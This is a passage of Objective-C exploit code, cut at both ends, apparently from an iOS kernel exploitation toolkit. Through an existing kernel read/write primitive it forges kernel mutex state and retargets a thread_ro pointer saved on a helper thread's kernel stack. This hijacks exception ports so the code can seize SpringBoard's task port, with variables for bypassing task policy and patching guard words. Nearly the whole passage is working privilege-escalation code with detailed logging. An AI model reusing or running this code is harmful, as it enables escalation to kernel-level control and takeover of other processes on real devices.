             * until the helper's real return trampoline reports success. */
            if (waitTicks != 0 && (waitTicks % 100) == 0 &&
                wakeRetries < 6) {
                ++wakeRetries;
                kern_return_t retryKR = RCDuoRepeatMutexWake(
                    wakeContext, wakeRetries, logger);
                if (retryKR != KERN_SUCCESS) break;
            }
            usleep(10000);
        }
        int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                               memory_order_relaxed);
        BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                memory_order_acquire);
        if (helperReleased) *helperReleased = helperExited;
        if (!helperExited || helperResult != KERN_SUCCESS) {
            if (error) *error = RCError(54, [NSString stringWithFormat:
                @"queued TRO helper failed to return: exited=%d result=0x%x wake_retries=%u",
                helperExited, helperResult, wakeRetries]);
            goto cleanup;
        }
        if (!scriptPassed) {
            RCLog(logger,
                @"RC DUO ARM RECOVERED helper_result=0x0 phase=%u flags=0x%x",
                workerResult.phase, workerResult.flags);
            goto cleanup;
        }
        if (postWake &&
            !RCDuoWorkerIOTROTrigger(gRCDuoWorkerIO, error)) {
            goto cleanup;
        }
        RCLog(logger,
            @"RC DUO ARM COMPLETE helper_result=0x0 mode=queued-worker wait_ms=%u post_wake_triggered=%d",
            waitTicks * 10, postWake != NULL);
        success = YES;
        goto cleanup;
    }
    if (!RCWriteMonotonicMax64(
            dummyThread + o->thread_mutex_lck_mtx_data, ownerCtid, error,
            @"dummy TRO lock owner")) goto cleanup;
    dummyLocked = YES;
    RCLog(logger, @"RC DUO IO phase=owner-store state=done");

    kr = thread_resume(helperMach);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(50, [NSString stringWithFormat:
            @"TRO helper thread_resume failed: 0x%x", kr]);
        goto cleanup;
    }
    helperResumed = YES;
    usleep(20000);

    uint64_t kstackAllocation = 0;
    uint64_t kernelSP = 0;
    uint64_t savedTro = 0;
    uint64_t savedMask = 0;
    RCLog(logger, @"RC DUO IO phase=helper-kstack state=begin");
    if (!RCReadPointer(helperThread + o->thread_machine_kstackptr,
                       &kstackAllocation, error, @"TRO helper kstack") ||
        !RCRead64(kstackAllocation + o->arm_kernel_saved_state_sp,
                  &kernelSP, error, @"TRO helper saved SP") ||
        !RCIsKernelPointer(kernelSP)) {
        if (error && !*error) *error = RCError(51,
            @"TRO helper saved SP was not a kernel pointer");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO IO phase=helper-kstack state=done");
    kernelSP = RCPointerForAccess(kernelSP);
    RCLog(logger, @"RC DUO ARM PARKED kstack=0x%016llx sp=0x%016llx",
          kstackAllocation, kernelSP);
    uint64_t troSlot = kernelSP + kDuoTROStackSlotFromKernelSP;
    uint64_t maskSlot = kernelSP + kDuoTROMaskFromKernelSP;
    RCLog(logger,
        @"RC DUO IO phase=stack-signature state=begin tro_slot=0x%016llx mask_slot=0x%016llx",
        troSlot, maskSlot);
    if (!RCRead64(troSlot, &savedTro, error, @"TRO helper saved X27") ||
        !RCRead64(maskSlot, &savedMask, error, @"TRO helper saved mask")) {
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO IO phase=stack-signature state=done tro=0x%016llx mask=0x%llx",
        savedTro, savedMask);
    if (savedTro != dummyTro || savedMask != (uint64_t)masks) {
        if (error) *error = RCError(52, [NSString stringWithFormat:
            @"TRO stack signature mismatch: tro=0x%016llx mask=0x%llx",
            savedTro, savedMask]);
        goto cleanup;
    }
    // The target is SpringBoard's oldest/list-head thread and its TRO owner,
    // task, predecessor, CTID, PAC keys, and injection fields were snapshotted
    // before this helper was created.  Do not re-read target objects while the
    // dummy mutex is forged: one Duo qword read expands to dozens of ANE model
    // loads, and run 9's three-read recheck starved watchdogd for 94 seconds.
    // Cyanide likewise consumes the captured TRO without dereferencing it after
    // the helper is parked.
    RCLog(logger,
        @"RC DUO IO phase=target-recheck state=skipped reason=prevalidated-oldest ctid=0x%x",
        targetCtid);
    RCLog(logger,
        @"RC DUO IO phase=retarget-exact state=begin slot=0x%016llx from=0x%016llx to=0x%016llx",
        troSlot, savedTro, targetTro);
    if (actionsMayBeInstalled) *actionsMayBeInstalled = YES;
    // The helper cannot consume saved X27 while it is blocked on the forged
    // mutex.  An exact qword store is therefore safe here and removes the
    // allocator-address ordering lottery imposed by H18's max carrier.
    if (!RCWrite64(troSlot, targetTro, error,
                   @"TRO helper stack retarget")) goto cleanup;
    RCLog(logger, @"RC DUO IO phase=retarget-exact state=issued");
    uint64_t retargetedTro = 0;
    RCLog(logger, @"RC DUO IO phase=retarget-readback state=begin");
    if (!RCRead64(troSlot, &retargetedTro, error,
                  @"TRO helper stack retarget readback") ||
        retargetedTro != targetTro) {
        if (error && !*error) *error = RCError(53, [NSString stringWithFormat:
            @"TRO retarget readback mismatch: got=0x%016llx expected=0x%016llx",
            retargetedTro, targetTro]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO IO phase=retarget-readback state=done value=0x%016llx",
        retargetedTro);
    success = YES;
    RCLog(logger,
        @"RC DUO ARM method=cyanide-tro slot=0x%016llx sp=0x%016llx mask=0x%llx port=0x%x",
        troSlot, kernelSP, (uint64_t)masks, exceptionPort);

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (!RCReadSessionEnd(&sessionError, @"TRO setup cleanup")) {
            success = NO;
            if (error && !*error) *error = sessionError;
        }
        readSessionOpen = NO;
    }
    if (dummyLocked) {
        NSError *unlockError = nil;
        uint64_t mutexAddress =
            dummyThread + o->thread_mutex_lck_mtx_data;
        uint64_t handoffValue = helperResumed
            ? UINT64_C(0x0000000040000000) : 0;
        BOOL handoffReady = YES;
        RCLog(logger,
            @"RC DUO IO phase=mutex-unlock state=begin address=0x%016llx",
            mutexAddress);
        if (helperResumed) {
            uint64_t liveMutex = 0;
            BOOL observedParkedState = NO;
            for (unsigned attempt = 1; attempt <= 3; ++attempt) {
                NSError *attemptError = nil;
                if (RCRead64(mutexAddress, &liveMutex, &attemptError,
                             @"dummy TRO live mutex")) {
                    uint32_t state = (uint32_t)liveMutex;
                    uint32_t owner = state & UINT32_C(0x0fffffff);
                    uint32_t flags = state & UINT32_C(0xf0000000);
                    uint32_t tails = (uint32_t)(liveMutex >> 32);
                    if (owner == ownerCtid &&
                        flags == UINT32_C(0x40000000) && tails == 0) {
                        observedParkedState = YES;
                        unlockError = nil;
                        break;
                    }
                    unlockError = RCError(54, [NSString stringWithFormat:
                        @"dummy TRO mutex was not parked safely: value=0x%016llx owner=0x%08x flags=0x%08x tails=0x%08x",
                        liveMutex, owner, flags, tails]);
                    RCLog(logger,
                        @"RC DUO IO phase=mutex-unlock state=retry attempt=%u value=0x%016llx owner=0x%08x flags=0x%08x tails=0x%08x",
                        attempt, liveMutex, owner, flags, tails);
                } else {
                    unlockError = attemptError;
                    RCLog(logger,
                        @"RC DUO IO phase=mutex-unlock state=retry attempt=%u error=%@",
                        attempt,
                        attemptError.localizedDescription ?: @"unknown");
                }
                usleep(20000);
            }
            if (!observedParkedState) {
                handoffReady = NO;
            } else {
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock state=observed value=0x%016llx handoff=0x%016llx",
                    liveMutex, handoffValue);
            }
        }
        // The sleeping helper has set NEEDS_WAKEUP, so clearing its owner is a
        // numeric decrease and cannot use the H18 max carrier.  Cyanide uses a
        // 32-bit exact store here.  Our exact qword carrier transiently clears
        // the qword; it is used only after proving both MCS tails are zero and
        // while the sole helper is asleep on the turnstile.
        if (!handoffReady ||
            !RCWrite64(mutexAddress, handoffValue, &unlockError,
                       @"dummy TRO unlock")) {
            success = NO;
            handoffReady = NO;
            if (error && !*error) *error = unlockError;
        } else {
            uint64_t handoffReadback = 0;
            BOOL readbackMatches = NO;
            for (unsigned attempt = 1; attempt <= 3; ++attempt) {
                NSError *attemptError = nil;
                if (RCRead64(mutexAddress, &handoffReadback, &attemptError,
                             @"dummy TRO unlock readback") &&
                    handoffReadback == handoffValue) {
                    readbackMatches = YES;
                    unlockError = nil;
                    break;
                }
                unlockError = attemptError ?: RCError(54,
                    [NSString stringWithFormat:
                        @"dummy TRO handoff readback mismatch: got=0x%016llx expected=0x%016llx",
                        handoffReadback, handoffValue]);
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock-readback state=retry attempt=%u value=0x%016llx error=%@",
                    attempt, handoffReadback,
                    unlockError.localizedDescription ?: @"unknown");
                usleep(20000);
            }
            if (!readbackMatches) {
                success = NO;
                if (error && !*error) *error = unlockError;
                handoffReady = NO;
            } else {
                if (dummyMutexSafe) *dummyMutexSafe = YES;
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock state=issued value=0x%016llx",
                    handoffReadback);
            }
        }
        if (helperResumed && handoffReady &&
            !RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased,
                                 logger, error)) {
            success = NO;
            if (dummyMutexSafe) *dummyMutexSafe = NO;
        }
        if (helperResumed && handoffReady) {
            RCLog(logger, @"RC DUO IO phase=helper-exit state=wait");
            unsigned waitTicks = 0;
            for (; waitTicks < 500; ++waitTicks) {
                if (atomic_load_explicit(&gRCDuoHelperExited,
                                         memory_order_acquire)) break;
                usleep(10000);
            }
            int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                                    memory_order_relaxed);
            BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                      memory_order_acquire);
            if (!helperExited) {
                success = NO;
                if (error && !*error) *error = RCError(54,
                    @"TRO helper did not return within 5 s after unlock");
            } else if (helperResult != KERN_SUCCESS) {
                success = NO;
                if (error && !*error) *error = RCError(54,
                    [NSString stringWithFormat:
                        @"thread_set_exception_ports returned 0x%x",
                        helperResult]);
            } else {
                RCLog(logger,
                    @"RC DUO IO phase=helper-exit state=done result=0x%x wait_ms=%u",
                    helperResult, waitTicks * 10);
            }
        }
        if (handoffReady && success) {
            // A successful helper return is the kernel's completion result.
            // Do not touch the captured TRO again until the target is parked
            // in our exception handler: threads_ro can disappear underneath
            // the multi-second ANE carrier even after an earlier validation.
            RCLog(logger, @"RC DUO ARM COMPLETE helper_result=0x0");
        }
        RCLog(logger, @"RC DUO ARM RELEASED success=%d mutex_safe=%d",
              success, dummyMutexSafe ? *dummyMutexSafe : 0);
    }
    if (helperResumed) {
        usleep(20000);
    } else if (helperPthread &&
               (!dummyMutexSafe || *dummyMutexSafe)) {
        pthread_cancel(helperPthread);
    }
    if (MACH_PORT_VALID(helperMach) &&
        (!dummyMutexSafe || *dummyMutexSafe)) {
        mach_port_deallocate(mach_task_self(), helperMach);
    }
    if (wakeContext) {
        int wakePhase = atomic_load_explicit(&wakeContext->phase,
                                             memory_order_acquire);
        BOOL wakeMayExit = !dummyMutexSafe || *dummyMutexSafe;
        if (wakeMayExit &&
            (wakePhase == RCDuoMutexWakeStarting ||
             wakePhase == RCDuoMutexWakeReady)) {
            atomic_store_explicit(&wakeContext->phase,
                                  RCDuoMutexWakeCancel,
                                  memory_order_release);
            for (unsigned tick = 0; tick < 200; ++tick) {
                wakePhase = atomic_load_explicit(&wakeContext->phase,
                                                 memory_order_acquire);
                if (wakePhase == RCDuoMutexWakeCancelled) break;
                usleep(10000);
            }
        }
        atomic_store_explicit(&wakeContext->stop, 1,
                              memory_order_release);
        wakePhase = atomic_load_explicit(&wakeContext->phase,
                                         memory_order_acquire);
        if (wakePthread &&
            (wakePhase == RCDuoMutexWakeDone ||
             wakePhase == RCDuoMutexWakeCancelled)) {
            pthread_join(wakePthread, NULL);
            wakeThreadReleased = YES;
        }
        if (wakeThreadReleased) {
            if (MACH_PORT_VALID(wakeMach))
                mach_port_deallocate(mach_task_self(), wakeMach);
            free(wakeContext);
        } else if (wakePthread) {
            RCLog(logger,
                @"RC DUO CLEANUP wake_owner_quarantined=1 phase=%d reboot_required=1",
                wakePhase);
        } else {
            free(wakeContext);
        }
    }
    return success;
}

BOOL krw_duo_owned_helper_probe(RCDuoWorkerIO *io,
                                const _Atomic BOOL *expired,
                                krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(74,
            @"owned helper proof requires exact Duo KRW");
        return NO;
    }
    gRCDuoWorkerIOQuarantined = NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    uint64_t selfProc = 0, selfTask = 0, selfThread = 0;
    uint64_t dummyThread = 0, dummyTro = 0;
    uint64_t targetThread = 0, targetTro = 0;
    uint32_t targetCtid = 0;
    mach_port_t selfMach = MACH_PORT_NULL;
    mach_port_t dummyMach = MACH_PORT_NULL;
    mach_port_t targetMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    BOOL attached = NO, quiesced = NO, dummyMutexSafe = YES;
    BOOL actionsMayBeInstalled = NO, handoffPassed = NO;
    BOOL helperReleased = NO;
    BOOL verified = NO;
    BOOL helperCallPreflight = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-helper-call-preflight"];
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-self-proc state=begin");
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-self-proc state=done");
    selfTask = selfProc + o->proc_task;
    selfMach = mach_thread_self();
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-self-thread state=begin");
    if (!MACH_PORT_VALID(selfMach) ||
        !RCResolvePortKobject(selfTask, selfMach, &selfThread,
                              &operationError)) goto cleanup;
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-self-thread state=done");
    RCLog(logger, @"RC DUO OWNED_HELPER setup=create-dummy state=begin");
    kern_return_t kr = thread_create(mach_task_self(), &dummyMach);
    RCLog(logger, @"RC DUO OWNED_HELPER setup=create-dummy state=done kr=0x%x", kr);
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-dummy state=begin");
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(dummyMach) ||
        !RCResolvePortKobject(selfTask, dummyMach, &dummyThread,
                              &operationError) ||
        !RCReadPointer(dummyThread + o->thread_t_tro, &dummyTro,
                       &operationError, @"owned dummy thread_ro")) {
        if (!operationError) operationError = RCError(75,
            @"could not create owned dummy thread");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-dummy state=done");
    RCLog(logger, @"RC DUO OWNED_HELPER setup=create-target state=begin");
    kr = thread_create(mach_task_self(), &targetMach);
    RCLog(logger, @"RC DUO OWNED_HELPER setup=create-target state=done kr=0x%x", kr);
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-target state=begin");
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(targetMach) ||
        !RCResolvePortKobject(selfTask, targetMach, &targetThread,
                              &operationError) ||
        !RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"owned target thread_ro") ||
        !RCRead32(targetThread + o->thread_ctid, &targetCtid,
                  &operationError, @"owned target ctid")) {
        if (!operationError) operationError = RCError(76,
            @"could not create owned target thread");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO OWNED_HELPER setup=resolve-target state=done");
    if (dummyTro == targetTro || !RCIsKernelPointer(dummyTro) ||
        !RCIsKernelPointer(targetTro)) {
        operationError = RCError(77, @"owned thread_ro pointers invalid");
        goto cleanup;
    }
    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    RCLog(logger,
        @"RC DUO OWNED_HELPER prepared=1 self=0x%016llx dummy=0x%016llx target=0x%016llx dummy_tro=0x%016llx target_tro=0x%016llx",
        selfThread, dummyThread, targetThread, dummyTro, targetTro);
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"owned-helper-pre-tro")) goto cleanup;
    if (!helperCallPreflight) {
        RCLog(logger, @"RC DUO OWNED_HELPER setup=connect-worker state=begin");
        if (!RCDuoWorkerIOConnect(io, expired, &operationError)) goto cleanup;
        RCLog(logger, @"RC DUO OWNED_HELPER setup=connect-worker state=done");
        if (!krw_duo_attach_worker_io(io, &operationError)) goto cleanup;
        attached = YES;
    }
    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS |
        EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    handoffPassed = RCSetExceptionPortWithTRODance(
        selfTask, selfTask, targetThread, targetTro,
        targetCtid, dummyMach, dummyThread, dummyTro, masks, exceptionPort,
        EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64, NULL,
        &actionsMayBeInstalled, &dummyMutexSafe, &helperReleased,
        logger, &operationError);
    if (handoffPassed && dummyMutexSafe) {
        exception_mask_t returnedMasks[EXC_TYPES_COUNT] = {0};
        exception_handler_t handlers[EXC_TYPES_COUNT] = {0};
        exception_behavior_t behaviors[EXC_TYPES_COUNT] = {0};
        thread_state_flavor_t flavors[EXC_TYPES_COUNT] = {0};
        mach_msg_type_number_t count = EXC_TYPES_COUNT;
        kr = thread_get_exception_ports(
            helperCallPreflight ? dummyMach : targetMach,
            EXC_MASK_BAD_ACCESS,
            returnedMasks, &count, handlers, behaviors, flavors);
        if (kr == KERN_SUCCESS) {
            for (mach_msg_type_number_t i = 0; i < count; ++i) {
                if ((returnedMasks[i] & EXC_MASK_BAD_ACCESS) &&
                    handlers[i] == exceptionPort &&
                    behaviors[i] == (EXCEPTION_STATE | MACH_EXCEPTION_CODES) &&
                    flavors[i] == ARM_THREAD_STATE64) {
                    verified = YES;
                }
                if (MACH_PORT_VALID(handlers[i]))
                    mach_port_deallocate(mach_task_self(), handlers[i]);
            }
        }
        RCLog(logger,
            @"RC DUO OWNED_HELPER mach_verify_kr=0x%x count=%u verified=%d",
            kr, count, verified);
        if (!verified && !operationError)
            operationError = RCError(78,
                @"owned exception port was not verified through Mach");
    }
    quiesced = RCQuiesceTransport(180000, logger, &operationError,
                                  @"owned-helper-post-tro");

cleanup:
    // A readback of the ownerless mutex is not proof that the helper exited.
    // Keep both owned threads alive whenever the handoff did not complete.
    if (!dummyMutexSafe ||
        (attached && (!quiesced || (!handoffPassed && !helperReleased)))) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
            @"RC DUO OWNED_HELPER quarantined=1 handoff=%d mutex_safe=%d helper_released=%d quiesced=%d reboot_required=1",
            handoffPassed, dummyMutexSafe, helperReleased, quiesced);
        if (error) *error = operationError ?: RCError(79,
            @"owned helper could not be safely released");
        return NO;
    }
    if (attached) krw_duo_detach_worker_io();
    if (MACH_PORT_VALID(targetMach)) {
        thread_terminate(targetMach);
        mach_port_deallocate(mach_task_self(), targetMach);
    }
    if (MACH_PORT_VALID(dummyMach)) {
        thread_terminate(dummyMach);
        mach_port_deallocate(mach_task_self(), dummyMach);
    }
    if (MACH_PORT_VALID(selfMach))
        mach_port_deallocate(mach_task_self(), selfMach);
    if (MACH_PORT_VALID(exceptionPort)) RCDestroyPort(exceptionPort);
    BOOL success = handoffPassed && verified && quiesced;
    RCLog(logger,
        @"RC DUO OWNED_HELPER pass=%d handoff=%d verified=%d quiesced=%d",
        success, handoffPassed, verified, quiesced);
    if (!success && error)
        *error = operationError ?: RCError(80,
            @"owned helper handoff did not complete");
    return success;
}

static BOOL RCValidateSpringBoardTaskPort(mach_port_t taskPort,
                                          pid_t expectedPID,
                                          BOOL requireRemoteMemory,
                                          krw_log_block_t logger,
                                          NSError **error) {
    task_basic_info_64_data_t basic = {0};
    mach_msg_type_number_t basicCount = TASK_BASIC_INFO_64_COUNT;
    kern_return_t basicKR = task_info(
        taskPort, TASK_BASIC_INFO_64, (task_info_t)&basic, &basicCount);
    task_dyld_info_data_t dyld = {0};
    mach_msg_type_number_t dyldCount = TASK_DYLD_INFO_COUNT;
    kern_return_t dyldKR = task_info(
        taskPort, TASK_DYLD_INFO, (task_info_t)&dyld, &dyldCount);
    pid_t observedPID = -1;
    kern_return_t pidKR = pid_for_task(taskPort, &observedPID);
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t threadCount = 0;
    kern_return_t threadsKR = task_threads(taskPort, &threads, &threadCount);
    RCLog(logger,
        @"RC DUO TASK_PORT mach_basic=0x%x dyld=0x%x pid_kr=0x%x pid=%d threads=0x%x count=%u all_image_info=0x%016llx",
        basicKR, dyldKR, pidKR, observedPID, threadsKR, threadCount,
        dyld.all_image_info_addr);
    if (threadsKR == KERN_SUCCESS) {
        for (mach_msg_type_number_t i = 0; i < threadCount; ++i) {
            if (MACH_PORT_VALID(threads[i]))
                mach_port_deallocate(mach_task_self(), threads[i]);
        }
        vm_deallocate(mach_task_self(), (vm_address_t)threads,
                      threadCount * sizeof(thread_act_t));
    }
    if (basicKR != KERN_SUCCESS ||
        basicCount != TASK_BASIC_INFO_64_COUNT ||
        pidKR != KERN_SUCCESS || observedPID != expectedPID ||
        threadsKR != KERN_SUCCESS || threadCount == 0) {
        if (error) *error = RCError(110,
            @"acquired right did not pass basic task/pid/thread validation");
        return NO;
    }
    if (!requireRemoteMemory) {
        RCLog(logger,
            @"RC DUO TASK_PORT platform_helper_validation=PASS identity=task-pid-threads remote_vm=deferred");
        return YES;
    }

    mach_vm_address_t scratch = 0;
    kern_return_t allocateKR = mach_vm_allocate(
        taskPort, &scratch, 0x4000, VM_FLAGS_ANYWHERE);
    const uint64_t canary[2] = {
        UINT64_C(0x44554f5441534b31),
        UINT64_C(0x4752415649545931),
    };
    uint64_t observed[2] = {0};
    kern_return_t writeKR = KERN_FAILURE;
    kern_return_t verifyKR = KERN_FAILURE;
    vm_size_t verifySize = 0;
    if (allocateKR == KERN_SUCCESS) {
        writeKR = mach_vm_write(
            taskPort, scratch, (vm_offset_t)(uintptr_t)canary,
            (mach_msg_type_number_t)sizeof(canary));
        if (writeKR == KERN_SUCCESS) {
            mach_vm_size_t modernVerifySize = 0;
            verifyKR = mach_vm_read_overwrite(
                taskPort, scratch, sizeof(observed),
                (mach_vm_address_t)(uintptr_t)observed,
                &modernVerifySize);
            verifySize = (vm_size_t)modernVerifySize;
        }
        mach_vm_deallocate(taskPort, scratch, 0x4000);
    }
    BOOL memoryVerified = allocateKR == KERN_SUCCESS &&
        writeKR == KERN_SUCCESS && verifyKR == KERN_SUCCESS &&
        verifySize == sizeof(observed) &&
        memcmp(canary, observed, sizeof(canary)) == 0;
    RCLog(logger,
        @"RC DUO TASK_PORT mach_vm_allocate=0x%x mach_vm_write=0x%x mach_vm_read=0x%x read_size=%llu canary=%d dyld_policy=0x%x",
        allocateKR, writeKR, verifyKR, verifySize, memoryVerified, dyldKR);
    if (!memoryVerified) {
        if (error) *error = RCError(111,
            @"task port did not pass remote read/allocate/write verification");
        return NO;
    }
    return YES;
}

static BOOL RCLogTaskMapAccessSnapshot(uint64_t selfTask,
                                       uint64_t targetTask,
                                       krw_log_block_t logger,
                                       NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t selfMap = 0, targetMap = 0;
    uint32_t selfFlags = 0, targetFlags = 0;
    NSError *operationError = nil;
    if (!RCReadSessionBegin(&operationError,
                            @"task map-access snapshot")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readOK =
        RCReadPointer(selfTask + o->task_map, &selfMap, &operationError,
                      @"self task map") &&
        RCRead32(selfTask + o->task_map_access_flags, &selfFlags,
                 &operationError, @"self task map-access flags") &&
        RCReadPointer(targetTask + o->task_map, &targetMap, &operationError,
                      @"target task map") &&
        RCRead32(targetTask + o->task_map_access_flags, &targetFlags,
                 &operationError, @"target task map-access flags");
    NSError *endError = nil;
    BOOL ended = RCReadSessionEnd(&endError, @"task map-access snapshot");
    if (!ended && !operationError) operationError = endError;
    if (!readOK || !ended) {
        if (error) *error = operationError ?: RCError(129,
            @"task map-access snapshot failed");
        return NO;
    }
    RCLog(logger,
        @"RC DUO TASK_PORT map_snapshot self_map=0x%016llx self_flags=0x%08x self_access=%d target_map=0x%016llx target_flags=0x%08x target_access=%d",
        selfMap, selfFlags, !!(selfFlags & 0x10), targetMap, targetFlags,
        !!(targetFlags & 0x10));
    return YES;
}

static kern_return_t RCClearThreadHandlerThroughTask(
    mach_port_t taskPort, uint32_t targetCtid, exception_mask_t masks,
    krw_log_block_t logger) {
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t threadCount = 0;
    kern_return_t result = task_threads(taskPort, &threads, &threadCount);
    if (result != KERN_SUCCESS) {
        RCLog(logger,
            @"RC DUO TASK_PORT handler_task_threads=0x%x count=0",
            result);
        return result;
    }
    kern_return_t firstFailure = KERN_INVALID_ARGUMENT;
    mach_msg_type_number_t cleared = 0;
    for (mach_msg_type_number_t i = 0; i < threadCount; ++i) {
        kern_return_t clearKR = thread_set_exception_ports(
            threads[i], masks, MACH_PORT_NULL,
            EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES, THREAD_STATE_NONE);
        if (clearKR == KERN_SUCCESS) {
            ++cleared;
        } else if (firstFailure == KERN_INVALID_ARGUMENT) {
            firstFailure = clearKR;
        }
    }
    result = cleared != 0 ? KERN_SUCCESS : firstFailure;
    for (mach_msg_type_number_t i = 0; i < threadCount; ++i) {
        if (MACH_PORT_VALID(threads[i]))
            mach_port_deallocate(mach_task_self(), threads[i]);
    }
    vm_deallocate(mach_task_self(), (vm_address_t)threads,
                  threadCount * sizeof(thread_act_t));
    RCLog(logger,
        @"RC DUO TASK_PORT handler_task_clear=0x%x count=%u cleared=%u target_ctid=0x%x",
        result, threadCount, cleared, targetCtid);
    return result;
}

static BOOL RCAcquireTargetTaskPort(
    RCDuoWorkerIO *io, const _Atomic BOOL *expired, pid_t targetPID,
    const char *expectedProcessName, mach_port_t registeredPort,
    mach_port_t *taskPort, BOOL requireRemoteMemory,
    krw_log_block_t logger, NSError **error) {
    if (taskPort) *taskPort = MACH_PORT_NULL;
    if (!io || targetPID <= 1 || !expectedProcessName ||
        strlen(expectedProcessName) == 0 ||
        !RCHasRetainedExceptionPortCapacity() ||
        !krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(112,
            @"target task-port acquisition requires exact Duo KRW and a free retained handler slot");
        return NO;
    }
    gRCDuoWorkerIOQuarantined = NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    NSError *readbackEndError = nil;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0;
    uint64_t targetTro = 0, targetListHead = 0, targetPrev = 0;
    uint64_t troOwner = 0, troTask = 0, originalActionsPointer = 0;
    uint32_t targetCtid = 0;
    uint64_t guardWordAddress = 0, originalGuardWord = 0;
    uint64_t deliverGuardWord = 0, machInfoAddress = 0;
    uint64_t codeAddress = 0, astWordAddress = 0;
    uint64_t originalMachInfo = 0, originalCode = 0;
    uint64_t originalASTWord = 0, guardCode = 0, astWord = 0;
    uint64_t taskPortWordAddress = 0, originalTaskPortWord = 0;
    uint64_t policyWordAddress = 0, originalPolicyWord = 0;
    mach_port_t dummyMach = MACH_PORT_NULL;
    uint64_t dummyThread = 0, dummyTro = 0;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    mach_port_t acquiredTask = MACH_PORT_NULL;
    RCDuoDefaultExceptionMessage message = {0};
    BOOL attached = NO, guardPatched = NO, guardFieldsPatched = NO;
    BOOL dummyMutexSafe = YES, helperReleased = NO;
    BOOL actionsMayBeInstalled = NO, messageReceived = NO;
    BOOL messageReplied = NO, handlerCleared = NO;
    BOOL postWakeRestored = NO, taskPortUpgraded = NO;
    BOOL taskPolicyBypassed = NO;
    BOOL registeredPortGrafted = NO;
    BOOL verified = NO, success = NO;
    // This path injects only EXC_GUARD. Keeping the temporary action scoped
    // to that one class also makes the public parked-thread clear exact.
    exception_mask_t masks = EXC_MASK_GUARD;

    // Attach the foreground worker first. Every expensive discovery read now
    // runs in the foreground process instead of stretching the background
    // controller's ANE carrier across tens of seconds per object.
    if (!RCDuoWorkerIOConnect(io, expired, &operationError) ||
        !krw_duo_attach_worker_io(io, &operationError)) goto cleanup;
    attached = YES;
    if (!RCDuoWorkerIOReadSessionBegin(io, &operationError)) goto cleanup;
    RCLog(logger,
        @"RC DUO TASK_PORT begin pid=%d expected=%s slide=0x%016llx worker_first=1 read_session=1 registered_port=0x%x",
        targetPID, expectedProcessName, info.kernelSlide, registeredPort);
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"target proc name") ||
        strcmp(targetName, expectedProcessName) != 0) {
        if (!operationError) operationError = RCError(113,
            [NSString stringWithFormat:
                @"target PID name '%s' did not match expected '%s'",
                targetName, expectedProcessName]);
        goto cleanup;
    }
    targetListHead = targetTask + o->task_threads;
    if (!RCReadPointer(targetListHead, &targetThread, &operationError,
                       @"SpringBoard first thread") ||
        !RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"SpringBoard thread_ro") ||
        !RCReadPointer(targetThread + o->thread_task_threads + 8,
                       &targetPrev, &operationError,
                       @"SpringBoard first-thread predecessor") ||
        !RCRead32(targetThread + o->thread_ctid, &targetCtid,
                  &operationError, @"SpringBoard first-thread ctid") ||
        !RCReadPointer(targetTro + o->thread_ro_owner, &troOwner,
                       &operationError, @"SpringBoard thread_ro owner") ||
